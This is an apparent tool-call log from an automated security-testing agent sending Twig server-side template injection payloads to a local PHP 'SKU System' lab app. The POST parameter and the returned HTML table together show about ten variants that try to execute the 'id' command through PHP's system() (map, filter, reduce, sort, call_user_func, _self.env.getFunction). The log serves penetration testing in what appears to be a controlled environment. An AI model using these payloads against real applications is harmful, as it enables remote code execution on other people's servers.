# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-4-2
- **Call ID**: 3EP5H4L8NXiUbX98n7vTj9pf3G4

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
method: POST
post-params: sku={{attribute(_self,'env').getFunction('system').callable|default('none')}}&name=ssti_attr_test&description=test
redirect-times: 3
show-request: "yes"
timeout: 10
url: http://127.0.0.1:8081/sku_add.php
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:8081/sku_add.php)
[info] redirect #1 [302] -> sku_system.php
[info] request packet (222 bytes):
GET /sku_system.php HTTP/1.1
Host: 127.0.0.1:8081
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Referer: //127.0.0.1:8081/sku_add.php


[info] remote 127.0.0.1:8081 is open
[info] dns: 189ns, connect: 158.477µs, server: 20.109831ms, total: 21.119035ms
[info] response: HTTP/1.1 200 OK (body size: 7628)
[info] request packet [size:222] saved to /home/djx/yakit-projects/temp/http-request-4261554957.txt
[info] response packet [size:7827] saved to /home/djx/yakit-projects/temp/http-response-2170860290.txt
[info] 1 redirects recorded, saved to /home/djx/yakit-projects/temp/http-redirect-logs-2027283298.txt
[info] response packet (7827 bytes):
HTTP/1.1 200 OK
Date: Fri, 29 May 2026 15:07:52 GMT
Server: Apache/2.4.56 (Debian)
X-Powered-By: PHP/8.0.30
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 7628

<!DOCTYPE html>
<html>
<head>
    <title>SKU System</title>
</head>
<body>
    <h1>SKU System</h1>
    <table border="1">
        <thead>
            <tr>
                <th>ID</th>
                <th>SKU</th>
                <th>Name</th>
                <th>Description</th>
                <th>Details</th>
                <th>Actions</th>
            </tr>
        </thead>
        <tbody>
                            <tr>
                    <td>1</td>
                    <td>test_sku</td>
                    <td>test_name</td>
                    <td>test_desc</td>
                    <td><a href="sku_product_detail.php?id=1">Details</a></td>
                    <td>
                        <form method="post" action="sku_delete.php" style="display:inline;">
                            <input type="hidden" name="id" value="1">
                            <button type="submit" onclick="return confirm('Are you sure you want to delete this SKU?');">Delete</button>
                        </form>
                    </td>
                </tr>
                            <tr>
                    <td>2</td>
                    <td>{{7*7}}</td>
                    <td>test</td>
                    <td>test</td>
                    <td><a href="sku_product_detail.php?id=2">Details</a></td>
                    <td>
                        <form method="post" action="sku_delete.php" style="display:inline;">
                            <input type="hidden" name="id" value="2">
                            <button type="submit" onclick="return confirm('Are you sure you want to delete this SKU?');">Delete</button>
                        </form>
                    </td>
                </tr>
                            <tr>
                    <td>3</td>
                    <td>{{[&#039;id&#039;]|map(&#039;system&#039;)|join}}</td>
                    <td>rce_test</td>
                    <td>test</td>
                    <td><a href="sku_product_detail.php?id=3">Details</a></td>
                    <td>
                        <form method="post" action="sku_delete.php" style="display:inline;">
                            <input type="hidden" name="id" value="3">
                            <button type="submit" onclick="return confirm('Are you sure you want to delete this SKU?');">Delete</button>
                        </form>
                    </td>
                </tr>
                            <tr>
                    <td>4</td>
                    <td>{{[&#039;id&#039;]|filter(&#039;system&#039;)}}</td>
                    <td>ssti_filter_test</td>
                    <td>test</td>
                    <td><a href="sku_product_detail.php?id=4">Details</a></td>
                    <td>
                        <form method="post" action="sku_delete.php" style="display:inline;">
                            <input type="hidden" name="id" value="4">
                            <button type="submit" onclick="return confirm('Are you sure you want to delete this SKU?');">Delete</button>
                        </form>
                    </td>
                </tr>
                            <tr>
                    <td>5</td>
                    <td>{{[&#039;id&#039;,&#039;&#039;]|reduce(&#039;system&#039;)}}</td>
                    <td>ssti_reduce_test</td>
                    <td>test</td>
                    <td><a href="sku_product_detail.php?id=5">Details</a></td>
                    <td>
                        <form method="post" action="sku_delete.php" style="display:inline;">
                            <input type="hidden" name="id" value="5">
                            <button type="submit" onclick="return confirm('Are you sure you want to delete this SKU?');">Delete</button>
                        </form>
                    </td>
                </tr>
                            <tr>
                    <td>6</td>
                    <td>{{[&#039;id&#039;]|map(&#039;call_user_func&#039;,&#039;system&#039;)|join}}</td>
                    <td>ssti_map_cuf_test</td>
                    <td>test</td>
                    <td><a href="sku_product_detail.php?id=6">Details</a></td>
                    <td>
                        <form method="post" action="sku_delete.php" style="display:inline;">
                            <input type="hidden" name="id" value="6">
                            <button type="submit" onclick="return confirm('Are you sure you want to delete this SKU?');">Delete</button>
                        </form>
                    </td>
                </tr>
                            <tr>
                    <td>7</td>
                    <td>{{_self.env.getFunction(&#039;system&#039;).callable|default(&#039;none&#039;)}}</td>
                    <td>ssti_self_env_test</td>
                    <td>test</td>
                    <td><a href="sku_product_detail.php?id=7">Details</a></td>
                    <td>
                        <form method="post" action="sku_delete.php" style="display:inline;">
                            <input type="hidden" name="id" value="7">
                            <button type="submit" onclick="return confirm('Are you sure you want to delete this SKU?');">Delete</button>
                        </form>
                    </td>
                </tr>
                            <tr>
                    <td>8</td>
                    <td>{% autoescape false %}{{[&#039;id&#039;]|map(&#039;system&#039;)|join}}{% endautoescape %}</td>
                    <td>ssti_autoescape_test</td>
                    <td>test</td>
                    <td><a href="sku_product_detail.php?id=8">Details</a></td>
                    <td>
                        <form method="post" action="sku_delete.php" style="display:inline;">
                            <input type="hidden" name="id" value="8">
                            <button type="submit" onclick="return confirm('Are you sure you want to delete this SKU?');">Delete</button>
                        </form>
                    </td>
                </tr>
                            <tr>
                    <td>9</td>
                    <td>{{[&#039;id&#039;]|sort(&#039;system&#039;)|join}}</td>
                    <td>ssti_sort_test</td>
                    <td>test</td>
                    <td><a href="sku_product_detail.php?id=9">Details</a></td>
                    <td>
                        <form method="post" action="sku_delete.php" style="display:inline;">
                            <input type="hidden" name="id" value="9">
                            <button type="submit" onclick="return confirm('Are you sure you want to delete this SKU?');">Delete</button>
                        </form>
                    </td>
                </tr>
                            <tr>
                    <td>10</td>
                    <td>{{attribute(_self,&#039;env&#039;).getFunction(&#039;system&#039;).callable|default(&#039;none&#039;)}}</td>
                    <td>ssti_attr_test</td>
                    <td>test</td>
                    <td><a href="sku_product_detail.php?id=10">Details</a></td>
                    <td>
                        <form method="post" action="sku_delete.php" style="display:inline;">
                            <input type="hidden" name="id" value="10">
                            <button type="submit" onclick="return confirm('Are you sure you want to delete this SKU?');">Delete</button>
                        </form>
                    </td>
                </tr>
                    </tbody>
    </table>
    <p><a href="index.php">Back</a></p>
</body>
</html>

``````````

## STDERR

(empty)
